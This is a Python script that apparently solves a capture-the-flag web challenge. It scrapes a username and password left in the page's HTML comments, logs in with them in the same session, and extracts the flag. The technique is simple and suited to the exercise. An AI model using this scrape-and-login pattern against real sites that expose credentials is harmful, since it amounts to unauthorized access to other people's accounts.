import requests
import re

url = 'http://challenge.tcshackquest.com:12960/'

def solve():
    session = requests.Session()
    
    try:
        # Step 1: GET the page to get valid credentials and session
        print('[-] Fetching page...')
        r = session.get(url)
        
        # Extract hidden credentials from comments
        username_match = re.search(r'<!-- Username="([^"]+)" -->', r.text)
        password_match = re.search(r'<!-- Password="([^"]+)" -->', r.text)
        
        if not username_match or not password_match:
            print('[!] Could not find hidden credentials!')
            return

        username = username_match.group(1)
        password = password_match.group(1)
        
        print(f'[+] Found Username: {username}')
        
        # Step 2: POST login with these credentials using the SAME session
        data = {
            'username': username,
            'password': password
        }
        
        print('[-] Logging in...')
        r_post = session.post(url, data=data)
        
        # Check for flag
        flag_match = re.search(r'HQX\{[^}]+\}', r_post.text)
        if flag_match:
            flag = flag_match.group(0)
            print(f'\n[+] FLAG FOUND: {flag}')
            with open('flag.txt', 'w') as f:
                f.write(flag)
            print('Flag written to flag.txt')
        else:
            print('Flag not found in response.')
            # Write response to debug
            with open('debug_response.html', 'w', encoding='utf-8') as f:
                f.write(r_post.text)

    except Exception as e:
        print(f'Error: {e}')

if __name__ == '__main__':
    solve()
